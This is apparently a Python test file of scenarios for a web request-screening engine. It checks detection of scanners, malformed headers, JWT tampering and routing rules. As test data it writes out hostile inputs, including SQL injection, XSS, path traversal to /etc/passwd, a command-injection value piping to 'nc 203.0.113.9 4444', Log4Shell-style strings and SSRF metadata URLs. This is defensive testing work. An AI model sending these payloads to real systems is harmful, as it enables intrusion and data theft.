"""Scenarios written by hand, one or more for each feature of the engine. README.md says how to add one."""
from __future__ import annotations

import base64
import json
from typing import Dict, List
from unittest import mock

from oluso.challenge import PASS_COOKIE, Challenges, solve
from oluso.policy import load_policy
from oluso.request import Request
from oluso.store import MemoryStore
from oluso.templates import template
from tests.helpers import ANDROID_WEBVIEW, CHROME_121, CHROME_159, IPHONE_SAFARI_15, chrome_headers

from .record import NOW, almost

SALT = "a test salt"
SECRET = "a test secret of 32 characters.."
HOST = "app.example.com"
ALICE, BOB, EVE = "203.0.113.10", "203.0.113.20", "198.51.100.66"
JSON = {"Content-Type": "application/json"}
FORM = {"Content-Type": "application/x-www-form-urlencoded"}


def policy(**extra) -> dict:
    return {"version": "test-1", "mode": "enforce", **extra}


def pack(*rules, **extra) -> dict:
    return {"name": "test-pack", "version": "1", "rules": list(rules), **extra}


def rule(rule_id: str, when: dict, stops: dict = None, weight: int = 60, **extra) -> dict:
    return {"id": rule_id, "version": 1, "description": f"The rule {rule_id}.", "weight": weight, "when": when,
            "examples": {"stops": [stops or {"path": "/"}]}, **extra}


def limit(name: str, by: str, most: int, window: int = 600, **extra) -> dict:
    return {"name": name, "by": by, "max": most, "window": window, **extra}


class Scene:
    """A scenario being written. Each call adds a step and moves the clock on by a second."""

    def __init__(self, name: str, about: str, policy_: dict = None, rulepack=None, engines: List[dict] = None,
                 event: bool = True, **options):
        self.name, self.about, self.event = name, about, event
        self.at = NOW
        self.engines = engines or [{"policy": policy_ or policy(), **({"rulepack": rulepack} if rulepack else {}),
                                    **({"options": options} if options else {})}]
        self.steps: List[dict] = []

    def add(self, do: str, **given) -> int:
        self.steps.append({"do": do, "at": self.at, **{k: v for k, v in given.items() if v is not None}})
        self.at += 1
        return len(self.steps) - 1

    @staticmethod
    def request(path: str = "/", method: str = "GET", host: str = HOST, headers=None, **options) -> dict:
        options.setdefault("ip", ALICE)
        return {"method": method, "host": host, "path": path,
                "headers": chrome_headers() if headers is None else headers, "options": options}

    def decide(self, path: str = "/", method: str = "GET", host: str = HOST, headers=None, action=None, target=None,
               account=None, keys=None, engine=None, needs_account=None, **options) -> int:
        return self.add("decide", engine=engine, action=action, target=target, account=account, keys=keys,
                        needs_account=needs_account, event=self.event or None,
                        request=self.request(path, method, host, headers, **options))

    def record(self, of: int, status: int = 200, outcome=None, keys=None) -> int:
        return self.add("record", of=of, status=status, outcome=outcome, keys=keys,
                        engine=self.steps[of].get("engine"))

    def visit(self, *args, status: int = 200, outcome=None, learned=None, **kwargs) -> int:
        """A request and the app's answer to it."""
        of = self.decide(*args, **kwargs)
        self.record(of, status, outcome, learned)
        return of

    def wait(self, seconds) -> None:
        self.at += seconds

    def data(self) -> dict:
        return {"name": self.name, "about": self.about, "engines": self.engines, "steps": self.steps}


# What a request carries

def _jwt(header: dict, signature: str = "c2lnbmF0dXJl") -> str:
    def part(data):
        return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).decode().rstrip("=")
    return f"{part(header)}.{part({'sub': '1'})}.{signature}"


def signals() -> List[Scene]:
    found = []

    def one(key: str, *requests, policy_=None, rulepack=None, about=None):
        scene = Scene(key, about or f"What raises {key}, and what doesn't", policy_, rulepack)
        for given in requests:
            scene.decide(**given)
        found.append(scene)

    def ua(value, **extra):
        return {"headers": {"User-Agent": value, "Accept-Language": "en", **extra}}

    def body(value, method="POST", path="/items", **headers):
        text = value if isinstance(value, str) else json.dumps(value, ensure_ascii=False)
        kind = {} if "Content_Type" in headers else JSON
        return {"path": path, "method": method, "body": text,
                "headers": chrome_headers(**kind, **{k.replace("_", "-"): v for k, v in headers.items()})}

    def form(text, path="/items"):
        return {"path": path, "method": "POST", "body": text, "headers": chrome_headers(**FORM)}

    def without(*names, **extra):
        return {"headers": {k: v for k, v in chrome_headers(**extra).items() if k not in names}}

    one("ordinary", {}, {"path": "/search", "query": "q=blue+shirt&page=2"},
        body({"name": "Blue shirt", "price": 12.5}),
        form("name=Blue+shirt&size=M"), {"headers": {"User-Agent": IPHONE_SAFARI_15, "Accept-Language": "en"}},
        {"headers": {"User-Agent": ANDROID_WEBVIEW, "Accept-Language": "en"}},
        about="Ordinary requests from ordinary browsers raise nothing")
    one("ua_missing", {"headers": {}}, {"headers": {"User-Agent": ""}}, {"headers": {}, "headers_complete": False})
    one("ua_attack_tool", ua("sqlmap/1.8#stable (https://sqlmap.org)"), ua("Nuclei - Open-source project"),
        ua("Mozilla/5.0 (compatible; Nmap Scripting Engine)"))
    one("attack_tool_user_agents", ua("Mozilla/5.0 [en] (X11, U; OpenVAS 9.0.3)"), ua("Wfuzz/3.1.0"),
        ua("Mozilla/5.0 (Hydra)"), ua("commix/v4.0-stable (https://commixproject.com)"), ua("SpiderFoot"),
        ua("CyberStrikeAI/1.0"), ua("libredtail-http"), ua("Hakai/2.0"), ua(" ZmEu "), ua("hakai/2.0"),
        ua("PolarisOffice/9.0"), ua("ORY Hydra/v2.2.0"), ua("WiFiMap/5.4 (iPhone; iOS 18.1)"), ua("Zapier"),
        ua("Katana/2.0"),
        ua("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:158.0) Gecko/20100101 Firefox/158.0",
           **{"Sec-Fetch-Site": "none"}),
        about="A tool from each category of the default pack's list, and user agents that only look like one")
    one("ua_scanner", ua("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"),
        ua("Mozilla/5.0 (compatible; Detectify) +https://detectify.com/bot/"),
        dict(ua("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"), asn=16509),
        dict(ua("Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)"), path="/.env"),
        ua("ExpanseTracker/1.0"))
    chrome_107 = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 13_0_1) AppleWebKit/537.36 (KHTML, like Gecko) "
                  "Chrome/107.0.0.0 Safari/537.36")
    one("a_scanner_inside_a_browser_string", ua("Mozilla/5.0 researchscan.comsys.rwth-aachen.de"),
        ua(chrome_107 + " ISSCyberRiskCrawler/1.1.4"), dict(ua(chrome_107 + " ISSCyberRiskCrawler/1.1.4"), asn=16509),
        dict(ua(chrome_107 + " ISSCyberRiskCrawler/1.1.4"), path="/.env"),
        ua("Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1; Netcraft SSL Server Survey - contact "
           "info@netcraft.com)"),
        ua("Mozilla/5.0 (compatible; CensysInspect/1.1)",
           **{"Sec-Fetch-Site": "none", "Sec-CH-UA": '"HeadlessChrome";v="159"'}),
        ua("Mozilla/5.0 sqlmap/1.8 CensysInspect/1.1"), ua("Mozilla/5.0 survey.example.com"),
        ua(chrome_107),
        about="A scanner that puts its name in a browser string the browser checks find fault with scores as the "
              "string would without the name")
    one("a_scanner_the_owner_hired", ua("TLS tester from https://testssl.sh/"),
        dict(ua("TLS tester from https://testssl.sh/"), path="/.env"),
        ua("Mozilla/5.0 [en] (X11, U; OpenVAS 9.0.3)"), ua("ExampleScan/2.0"), ua("Nikto/2.5.0"),
        {"headers": chrome_headers(**{"Trace-Test": "Nikto"})}, rulepack={
            "name": "hired", "version": "1", "extends": "oluso:default",
            "remove": {"scanner_user_agent_markers": ["TLS tester from https://testssl.sh", "no-pack-lists-this"],
                       "bad_user_agent_markers": ["OpenVAS"], "tool_headers": ["trace-test: nikto"]},
            "scanner_user_agent_markers": ["ExampleScan"]},
        about="A pack that leaves out an entry of the default pack: the name stops counting, and what it sends doesn't")
    one("attack_tool_header", {"headers": chrome_headers(**{"X-Arachni-Scan-Seed": "5d1"})},
        {"headers": chrome_headers(**{"X-Zap-Scan-Id": ""})}, {"headers": chrome_headers(**{"Trace-Test": "Nikto"})},
        {"headers": chrome_headers(Cookie="a=1; CustomCookie=WebInspect0")},
        {"headers": chrome_headers(**{"Trace-Test": "1"})}, {"headers": chrome_headers(**{"X-Scan-Id": "5d1"})},
        {"headers": chrome_headers(**{"X-Note": "x-arachni-scan-seed"})})
    one("attack_tool_paths", {"path": "/nmaplowercheck1766500000"}, {"path": "/NmapUpperCheck1766500000"},
        {"path": "/Nmap/folder/check1766500000"}, {"path": "/HNAP1"},
        {"path": "/nice%20ports%2C/Tri%6Eity.txt%2ebak"}, {"path": "/nice ports,/Trinity.txt.bak"},
        {"path": "/lib/phpunit/src/Util/PHP/eval-stdin.php"}, {"path": "/GponForm/diag_Form"},
        {"path": "/nikto-test-AbCd1234.html", "method": "DELETE"}, {"path": "/wapiti3-8f2k1a"},
        *[{"path": path, "ip": BOB} for path in ("/blog/nmap-guide", "/ports/nice", "/tools/nikto-review")],
        about="Paths only a scanner or a botnet asks for, and paths that only mention one")
    one("attack_tool_text", {"path": "/search", "query": "q=%3Cb+class%3Ddalfox%3E"},
        {"path": "/search", "query": "q=$%7B$%7B::-j%7Dndi:x%7D"}, body({"name": "arachni_name"}),
        body("0x[]=androxgh0st", Content_Type="application/x-www-form-urlencoded"),
        {"headers": chrome_headers(**{"X-Api-Version": "${${lower:j}ndi:x}"})},
        {"path": "/search", "query": "q=%3Cpwn%3E%26hack;%3C/pwn%3E"},
        {"path": "/%u000aX-Injected-Header-By:crlfuzz"},
        {"headers": chrome_headers(Referer="93e4r0-CVE-2014-6278: true")},
        {"path": "/search", "query": "q=nmap"}, {"path": "/search", "query": "q=acunetix+vs+nessus"},
        body({"review": "How to stop nikto, sqlmap, and hydra scans"}),
        about="Text that attack tools leave in values, and text that only names a tool")
    one("ua_forged", ua("Mozilla/5.0 (X11; Linux) SomeBot"), ua("Mozilla/5.0"),
        ua("Mozilla/5.0 (compatible; ExampleBot/1.0; +https://example.com/bot)"))
    one("campaign_user_agents", ua("Mozilla/5.0 (Example Campaign)"), ua("Mozlila/5.0 (X11; Linux) Gecko"),
        ua("EXAMPLE-SCANNER/2"), ua("Example-Automaton/1"), ua("example-tool/3"), rulepack={
            "name": "campaign", "version": "1", "extends": "oluso:default",
            "bad_user_agents": ["Mozilla/5.0 (Example Campaign)"],
            "bad_user_agent_markers": ["mozlila/", "example-scanner"],
            "automation_markers": ["example-automaton"], "tool_user_agent_prefixes": ["example-tool"]},
        about="User agents that a business's own rule pack names")
    one("ua_automation", ua(CHROME_159.replace("Chrome/", "HeadlessChrome/")), without(**{
        "Sec-Ch-Ua": '"HeadlessChrome";v="159", "Chromium";v="159"'}))
    one("ua_tool", ua("curl/8.5.0"), ua("python-requests/2.32.0"), ua("Go-http-client/2.0"), ua("ExampleApp/3.1"))
    one("ua_stale_browser", {"headers": chrome_headers(CHROME_121)},
        ua("Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1)"),
        ua("Opera/9.80 (Windows NT 6.1) Presto/2.12.388 Version/12.18"),
        ua("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:60.0) Gecko/20100101 Firefox/60.0"),
        ua("Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0"),
        ua("Mozilla/5.0 (Macintosh; Intel Mac OS X 10.14; rv:115.0) Gecko/20100101 Firefox/115.0"),
        ua("Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:115.0) Gecko/20100101 Firefox/115.0"))
    one("ua_impossible_version", {"headers": chrome_headers(CHROME_159.replace("159.0.0.0", "159.0.6099.1"))},
        {"headers": chrome_headers(CHROME_159.replace("159.0.0.0", "159.0.0"))})
    one("ua_header_mismatch", ua("curl/8.5.0", **{"Sec-Fetch-Site": "same-origin"}))
    one("no_accept_language", without("Accept-Language"), dict(without("Accept-Language"), headers_complete=False))
    one("no_fetch_metadata", without("Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest"))
    one("origin_without_fetch_metadata", dict(without("Sec-Fetch-Site", "Sec-Fetch-Mode", "Sec-Fetch-Dest",
                                                      Origin="https://app.example.com"), method="POST"))
    one("fetch_metadata_mismatch",
        {"headers": chrome_headers(**{"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "empty"})},
        {"headers": chrome_headers(**{"Sec-Fetch-Site": "sideways"})},
        {"headers": chrome_headers(**{"Sec-Fetch-Site": "same-origin", "Origin": "https://other.example.net"}),
         "method": "POST"},
        {"headers": chrome_headers(**{"Sec-Fetch-Mode": "navigate", "Sec-Fetch-Dest": "document"}), "method": "POST"})
    one("client_hints_mismatch", {"headers": chrome_headers(platform='"macOS"')},
        {"headers": chrome_headers(**{"Sec-Ch-Ua-Mobile": "?1"})},
        {"headers": chrome_headers(**{"Sec-Ch-Ua": '"Chromium";v="120", "Google Chrome";v="120"'})})
    one("client_hints_missing", dict(without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"), scheme="https"),
        dict(without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"), scheme="http"),
        without("Sec-Ch-Ua", "Sec-Ch-Ua-Mobile", "Sec-Ch-Ua-Platform"))
    one("scanner_path", {"path": "/.env"}, {"path": "/wp-login.php"}, {"path": "/%2eenv"},
        {"path": "/static/../.git/config"},
        {"path": "/environment"}, {"path": "/a/.git/HEAD"}, {"path": "/wp-content/style.css"},
        {"path": "/wp-content/style.css%0a"}, {"path": "/wp-content/x.php/style.css"},
        *[{"path": f"/wp-content/cache/background-css/1/{site}/wp-content/themes/t/style.css"}
          for site in ("example.pl", "www.example.pl", "example.com.py")],
        {"path": "/cgi-bin/search.pl/style.css"}, {"path": "/cgi-bin/example/logo.png"},
        {"path": "/cgi-bin/.%2e/.%2e/bin/sh"},
        {"path": "/cgi-bin/luci/;stok=/locale"}, {"path": "/CGI-BIN/php-cgi.exe"}, {"path": "/cgi-bin/;id"},
        {"path": "/cgi-bin/x/%252e%%32%65/y"}, {"path": "/cgi-bin/x\\..%5cy"}, {"path": "/cgi-bin/php"},
        {"path": "/cgi-bin/phpThumb/logo.jpg"}, {"path": "/cgi-bin/%E3%81%82.png"}, {"path": "/ztp/cgi-bin/handler"},
        *[{"path": path + tail} for tail in ("", "/x.css") for path in (
            "/cgi-bin/luci", "/cgi-bin/;id", "/%63gi-bin/.%2e/.%2e/bin/sh", "/cgi-bin%2f.%2e/.%2e/bin/sh",
            "/cgi-bin%2f%c0%ae%c0%ae/bin/sh", "/cgi-bin/x/%%32e%%32e/y", "/ztp/cgi-bin", "/cgi-bin;a/luci")],
        {"path": "/cgi-bin/php-cgi%3f.css"}, {"path": "/cgi-bin/php-cgi%00.css"}, {"path": "/cgi-bin//%3bid"})
    one("cgi_path", {"path": "/cgi-bin/m", "query": "ci=site-1&at=view&rt=banner"}, {"path": "/%63gi-bin/sync.cgi"},
        {"path": "/cgi-bin"}, {"path": "/cgi-bin/m", "headers": {"User-Agent": "curl/8.5.0"}},
        {"path": "/cgi-bin/logo.gif"}, {"path": "/fcgi-bin/dispatch.fcgi"}, {"path": "/scripts/cgi-bin/order.pl"},
        {"path": "/scripts/cgi-bin/php/test.cgi"}, {"path": "/cgi-bin/phpThumb.cgi"},
        {"path": "/cgi-bin/%E3%81%82.cgi"}, {"path": "/cgi-bin/viewvc.cgi/*docroot*/styles.css"},
        {"path": "/cgi-bin/x.sh/a.css"}, {"path": "/x.php/cgi-bin/a.png"}, {"path": "/cgi-bin//logo.gif"},
        {"path": "/cgi-bin/my%20logo.gif"}, {"path": "/cgi-bin/100%2525.gif"},
        *[{"path": f"/cgi-bin/{folder}/{name}"} for folder in ("images", "css", "Fonts", "scripts", "images/x.sh")
          for name in ("a.png", "nav/a.png", "a.pl")],
        policy_=policy(routes=[{"name": "scripts", "path_prefix": "/scripts/cgi-bin/"}]))
    one("injection_probe", {"path": "/search", "query": "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"},
        {"path": "/search", "query": "q=%7B%7B7*7%7D%7D"}, {"path": "/files", "query": "name=..%2F..%2Fetc%2Fpasswd"},
        {"path": "/files", "query": "name=..%5C..%5Cwindows%5Cwin.ini"},
        body({"user": {"$ne": None}}), {"path": "/search", "query": "user[$gt]="},
        body({"bio": "<img src=x onerror=alert(1)>"}), {"path": "/search", "query": "q=\uff1cscript\uff1ealert(1)"},
        body({"price": "$20 or $30", "note": "a < b and c > d"}))
    one("script_injection", {"path": "/search", "query": "q=%3Cscript%3Ealert(1)%3C%2Fscript%3E"},
        {"path": "/r", "query": "next=java%09script:alert(1)"}, {"path": "/r", "query": "next=vbscript:msgbox(1)"},
        {"path": "/a", "query": "x=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E"},
        {"path": "/p", "query": "x=%253Cscript%253E"},
        body({"html": "<script src=https://cdn.example.com/embed.js></script>"}),
        {"path": "/search", "query": "q=javascript+tutorial"}, {"path": "/blog/javascript-tips"},
        {"path": "/docs", "query": "topic=%3Cscripts%3E"})
    one("binary_body", body(bytes.fromhex("3051304f304d304b3049300906052b0e03021a05000414105fa17ad308c88c27e1a3cb4f9d0e"
                                          "2b6c7d8e9fa00414c3b1c9e7f0a2d4e6f8091a2b3c4d5e6f708192a3b40210012f8c3e5d")
                            .decode("utf-8", "replace"), path="/", Content_Type="application/ocsp-request"),
        about="A browser's binary certificate check (OCSP) raises nothing")
    one("sql_injection", {"path": "/items", "query": "id=1%27%20OR%20%271%27=%271"},
        {"path": "/items", "query": "id=1+UNION+SELECT+username,password+FROM+users--"},
        {"path": "/items", "query": "id=1;+DROP+TABLE+users"}, {"path": "/items/1' AND SLEEP(5)-- "},
        body({"email": "a@example.com' OR 1=1--"}), form("id=1%252527%20OR%201=1"),
        body({"note": "Select one or two from the menu, and drop by the table"}))
    one("sql_probe", {"path": "/items", "query": "id=5%27"}, {"path": "/items", "query": "id=5%22"},
        {"path": "/items", "query": "id=3%20%27"}, {"path": "/items", "query": "q=hello+world%27s"},
        {"path": "/items", "query": "name=O%27Brien"}, {"path": "/items", "query": "id=1+AND+1=1"})
    one("command_injection", {"path": "/ping", "query": "host=example.com;cat+/etc/passwd"},
        {"path": "/ping", "query": "host=$(id)"}, {"path": "/ping", "query": "host=`whoami`"},
        body({"file": "report.pdf | nc 203.0.113.9 4444"}), body({"note": "salt; pepper | cumin"}))
    one("crlf_injection", {"path": "/go", "query": "to=/home%0d%0aSet-Cookie:%20a=1"},
        {"path": "/go", "query": "to=/home%0aLocation:%20https://example.com"}, body({"note": "one\r\ntwo: three"}))
    one("parameter_flood", {"path": "/search", "query": "&".join(f"p{i}=1" for i in range(101))},
        {"path": "/search", "query": "&".join(f"p{i}=1" for i in range(99))},
        body({f"k{i}": 1 for i in range(120)}))
    one("unread_input", dict(body('{"a": 1'), body_complete=False), body("[" * 40 + "]" * 40),
        body("[" + ",".join("1" for _ in range(2010)) + "]"), body('{"a": 1'))
    named, plain = 'form-data; name="q"', "Content-Type: text/plain; charset="
    one("part_headers", *[body("--b\r\n" + "".join(f"{line}\r\n" for line in lines) + "\r\ncaf\u00e9\r\n--b--\r\n",
                               Content_Type="multipart/form-data; boundary=b") for lines in (
        [f"Content-Disposition: {named}", *more] for more in (
            ["Content-Length: 5"], ["Content-Length: 4"], ["Content-Length: 05"], ["Content-Length: +5"],
            ["Content-Length: 5 "], ["Content-Length:"], ["Content-Length: 5", "content-length: 5"],
            ["Content-Transfer-Encoding: binary", plain + "utf-8", "Content-Length: 5"],
            ["Content-Transfer-Encoding: 8bit", plain + "ISO-8859-1"], ["content-transfer-encoding: 7BIT "],
            ["Content-Transfer-Encoding: base64"], ["Content-Transfer-Encoding: binary; x=1"],
            ["Content-Transfer-Encoding: binary", "Content-Transfer-Encoding: base64"], [plain + '"US-ASCII"'],
            [plain + "utf-16"], ["Content-Type: application/json"], ["Content-Language: en"]))],
        *[body(f"--b\r\nContent-Disposition: form-data; {given}\r\n\r\n7\r\n--b--\r\n",
               Content_Type="multipart/form-data; boundary=b") for given in (
            "name=q", "name=q; filename=a.txt", "name='q'", "name=q r", "name=q;name=r", "name=caf\u00e9", "name=",
            "name=q; filename*=utf-8''a.txt", 'name="q"; filename=a.txt\r\nContent-Length: 12',
            'name="q"; filename=a.txt\r\nContent-Length: 3\r\n\r\n\ufffd',
            'name="q"\r\nContent-Length: 6\r\n\r\n\ufffd',
            'name="q"; filename=a.txt\r\nContent-Length: x')],
        about="Part headers that every parser reads the same way, as an app's HTTP library writes them, and ones none "
              "can be sure of")
    one("json_in_one_run", *[body(text) for text in (
        "U2FsdGVkX1+vupppZksvRf5pq5g5XjFRIipRkwB0K1Y=", "eyJhbGciOiJkaXIifQ..aXY.Y2lwaGVy.dGFn", "0a1b2c==", "abc===",
        "=abc", "a b", "a&b=c", '"abc', "'abc'", " YWJj\n", "caf\u00e9", "[abc", "")],
        body("YWJj", Content_Type="text/plain"),
        *[body(text, Content_Type=kind) for text in ("YWJj", "YWJjZA==", "is_admin=") for kind in (
            "application/json; charset=utf-8", "Application/JSON ;a=b", "application/vnd.api+json",
            "application/x-www-form-urlencoded; a=json", "application/x-www-form-urlencoded, text/a+json",
            "application/x-json", "+json")],
        policy_=policy(actions={"default": {"forbidden_fields": ["is_admin"]}}),
        about="A body labeled JSON that is one run of base64, hex, or a token holds no field to miss")
    one("oob_callback", body({"site": "https://a.dnslog.cn/x"}), {"path": "/contact", "query": "email=a@b.dnslog.cn"},
        body({"site": "https://notdnslog.example.com/"}))
    one("oob_callback_boundaries", *[dict(body({"site": f"see https://{host}/x"}), ip=ip) for ip, hosts in (
        (EVE, ("interact.sh", "a1.interact.sh", "oast.pro", "x.y.oast.fun", "a.odiss.eu")),
        (BOB, ("toast.pro", "my-oast.pro", "interact.shop", "interact.sh.example.com", "melodiss.eu")))
        for host in hosts],
        about="A callback domain matches itself and its subdomains, and no longer name")
    callback, hashed = "d4r1tkqe0h7v2m9c3b5aybndrfg8ejkmc", "v3b9d1c7e5a4f8b6d2c1e9a7b4c6d8e1f"
    one("oob_callback_shape", body({"url": f"https://{callback}.cb.example.net/"}),
        {"path": "/preview", "query": f"host={callback}.example.net%00.png"},
        {"path": "/preview", "query": f"host={callback}.example.zip"}, {"path": f"/favicon/{callback}.example.com.png"},
        {"path": f"/proxy/{callback}.example.net/logo.png"},
        {"path": "/preview", "query": f"host={callback}.js.example.net"},
        {"path": f"/favicon/{callback}.example.io.ico"}, {"path": f"/thumbs/{hashed[1:]}s.jpg"},
        {"path": f"/static/{hashed}.webmanifest"}, {"path": f"/static/{hashed}.lib@2.js"},
        {"headers": chrome_headers(Referer=f"http://{callback}\u3002example.net/")},
        {"headers": chrome_headers(Referer=f"https://app.example.com/?u=http%253A%252F%252F{callback}.example.net")},
        {"headers": chrome_headers(Cookie=f"sid={callback}.c2lnbmF0dXJl; next=/")},
        {"headers": chrome_headers(Cookie=f"next=http%3A%2F%2F{callback[:5]}\u00ad{callback[5:]}.example.net")},
        {"headers": chrome_headers(Cookie=f"next=`nslookup+{callback}.example.net`")},
        {"path": f"/static/{hashed}.global-head.min.js"}, {"path": f"/static/{hashed}.main.css.map"},
        {"path": f"/static/{hashed}.nav_menu.js"}, {"path": f"/static/{hashed}.12"},
        body({"slowest": f"https://static.example.com/js/{hashed}.functions.js?v=2"}))
    one("callback_to_sender", dict(body({"url": "http://203.0.113.10:8000/x"})),
        dict(body({"url": "http://203.0.113.10:8000/x"}), ip=BOB), body({"url": "http://3405803786/"}),
        body({"url": "http://[::ffff:203.0.113.10]/"}), dict(body({"url": "http://[2001:db8::5]/"}), ip="2001:db8::5"))
    one("single_label_url", body({"url": "http://intranetbox/"}), body({"url": "http://localhost:8080/"}))
    one("ip_literal_url", body({"url": "http://8.8.8.8/"}), body({"url": "http://134744072/"}))
    one("deserialization_probe", body({"data": "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=="}),
        {"headers": chrome_headers(Cookie="state=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==")},
        body({"data": "gAJ9Lg=="}), body({"data": 'O:8:"stdClass":1:{s:1:"a";i:1;}'}))
    one("prototype_pollution", body('{"__proto__": {"admin": true}}'),
        body('{"constructor": {"prototype": {"admin": true}}}'), {"path": "/items", "query": "__proto__[admin]=1"},
        body({"proto": "a", "constructor": "Acme"}))
    one("internal_url", *[body({"url": url}) for url in (
        "http://169.254.169.254/latest/meta-data/", "http://10.0.0.5/", "http://127.0.0.1:6379/", "http://2130706433/",
        "http://0x7f.0.0.1/", "http://0177.0.0.1/", "http://127.1/", "http://[::1]/",
        "http://[::ffff:169.254.169.254]/",
        "http:\\\\10.0.0.5\\", "HTTP:/10.0.0.5/", "http://metadata.google.internal/", "gopher://example.com/_x",
        "http://user@10.0.0.5/", "http://10.0.0.5.nip.io/", "http://\uff11\uff12\uff17.0.0.1/", "http://192.0.2.7/",
        "https://hooks.example.com/oluso")])
    one("internal_url_mention", body({"note": "I set it up on http://192.168.1.10/admin and it works"}),
        body({"note": "It reads http://169.254.169.254/latest/ and stops"}))
    one("open_redirector", body({"url": "https://httpbin.org/redirect-to?url=https://example.com"}))
    one("tor", {"country": "T1"}, {"country": "DE"}, {"ip": "192.0.2.99"}, rulepack={
        "name": "tor-list", "version": "1", "extends": "oluso:default", "tor_exit_ips": ["192.0.2.99"]})
    one("datacenter", {"asn": 16509}, {"asn": 64496}, {"asn": 64497}, rulepack={
        "name": "asns", "version": "1", "extends": "oluso:default", "datacenter_asns": {"64497": "Example Hosting"}})
    one("blocked_network", {"ip": EVE}, {"ip": "2001:db8:bad::1"}, {"ip": "192.0.2.1"}, {"ip": ALICE}, rulepack={
        "name": "blocks", "version": "1", "extends": "oluso:default", "blocked_networks": [
            {"cidr": "198.51.100.0/24", "reason": "a test range", "expires": "2027-06-30"},
            {"cidr": "2001:db8:bad::/48", "reason": "a test range"},
            {"cidr": "192.0.2.0/24", "reason": "an old block", "expires": "2027-01-14"}]})
    found[-1].wait(200 * 86400)  # past June 30
    found[-1].decide(ip=EVE)
    one("jwt_tampered", *[{"headers": chrome_headers(Authorization=f"Bearer {token}")} for token in (
        _jwt({"alg": "none"}, ""), _jwt({"alg": "HS256", "kid": "../../dev/null"}),
        _jwt({"alg": "RS256", "jku": "https://example.net/keys"}), _jwt({"alg": "HS256"}, ""), _jwt({"alg": "HS256"}),
        "not.a.token")], {"headers": chrome_headers(Cookie=f"token={_jwt({'alg': 'NONE'}, '')}")})
    one("forbidden_field", body({"email": "a@example.com", "isAdmin": True}), form("email=a&is-admin=1"),
        body({"user": {"role": "owner"}}), body({"roleplay": "yes"}), {"path": "/items", "query": "is_admin=1"},
        policy_=policy(actions={"default": {"forbidden_fields": ["is_admin", "role"]}}))
    one("desync_probe", body("x=1", **{"Content_Length": "3", "Transfer_Encoding": "chunked"}),
        body("x=1", **{"Transfer_Encoding": "xchunked"}), body("x=1", **{"Transfer_Encoding": "chunked"}),
        {"method": "POST", "headers": [["User-Agent", "curl/8.5.0"], ["Content-Length", "3"], ["Content-Length", "4"]]},
        {"method": "POST", "headers": [["User-Agent", "curl/8.5.0"], ["Transfer-Encoding ", "chunked"]]})
    one("target_fragment", {"path": "/account", "fragment": True}, {"path": "/account"})
    one("crawler_unverified", {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; "
                                                         "+http://www.google.com/bot.html)"}, "ip": EVE},
        {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
         "ip": "66.249.66.1"},
        {"headers": {"User-Agent": "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"},
         "ip": ""}, about="A crawler's name from an address it doesn't publish, and from one it does")
    return found


# Routes, trust, and the verdict

def routes() -> List[Scene]:
    kinds = Scene("kinds", "Human, machine, and decoy routes, and which one a path belongs to", policy(
        session_keys=["sid"], routes=[
            {"name": "api", "path_prefix": "/api/", "action": "api"},
            {"name": "api-admin", "path_prefix": "/api/admin/", "action": "admin"},
            {"name": "hook", "path_prefix": "/hooks/pay/", "kind": "machine", "action": "hook",
             "allow_networks": ["192.0.2.0/28", "2001:db8:1::/48"]},
            {"name": "partner", "path_prefix": "/hooks/partner/", "kind": "machine", "allow_asns": [64500]},
            {"name": "write", "path_prefix": "/items/", "methods": ["POST", "DELETE"], "action": "write"},
            {"name": "item-export", "path_prefix": "/items/{id}/export", "action": "export"},
            {"name": "trap", "path_prefix": "/old-admin/", "decoy": True}],
        actions={"api": {}, "admin": {"challenge_at": 30, "block_at": 50}, "hook": {}, "write": {}, "export": {}}),
        target_salt=SALT)
    for path in ("/api/items", "/api/admin/users", "/api", "/apiary", "/items/5", "/items/5/export", "/Items/5/Export"):
        kinds.decide(path)
    kinds.decide("/items/5", "POST")
    kinds.decide("/items/5", "GET", headers=chrome_headers(**{"X-HTTP-Method-Override": "DELETE"}))
    for ip in ("192.0.2.5", "192.0.2.99", "2001:db8:1::5", "2001:db8:2::5", ""):
        kinds.decide("/hooks/pay/1", "POST", headers={"User-Agent": "PayService/1.0"}, ip=ip)
    kinds.decide("/hooks/partner/1", "POST", headers={}, ip="192.0.2.5", asn=64500)
    kinds.decide("/hooks/partner/1", "POST", headers={}, ip="192.0.2.5", asn=64501)
    kinds.decide("/old-admin/", ip=EVE, headers=chrome_headers(Cookie="sid=s1"))
    kinds.decide("/api/items", ip=EVE)
    kinds.decide("/api/items", ip=BOB, headers=chrome_headers(Cookie="sid=s1"))
    kinds.wait(90 * 86400)
    kinds.decide("/api/items", ip=EVE)

    variants = Scene("path_variants", "Other spellings of a route's path reach the route, and are noted", policy(
        routes=[{"name": "login", "path_prefix": "/api/login/", "action": "login"}], actions={"login": {}}))
    for path in ("/api/login/", "/api/login", "/API/Login/", "//api//login/", "/api/./login/", "/api/x/../login/",
                 "/api/%6cogin/", "/api/%256cogin/", "/api/login;v=1/", "/api\\login/", "/api/login/%00",
                 "/api/lo\u0261in/"):
        variants.decide(path)

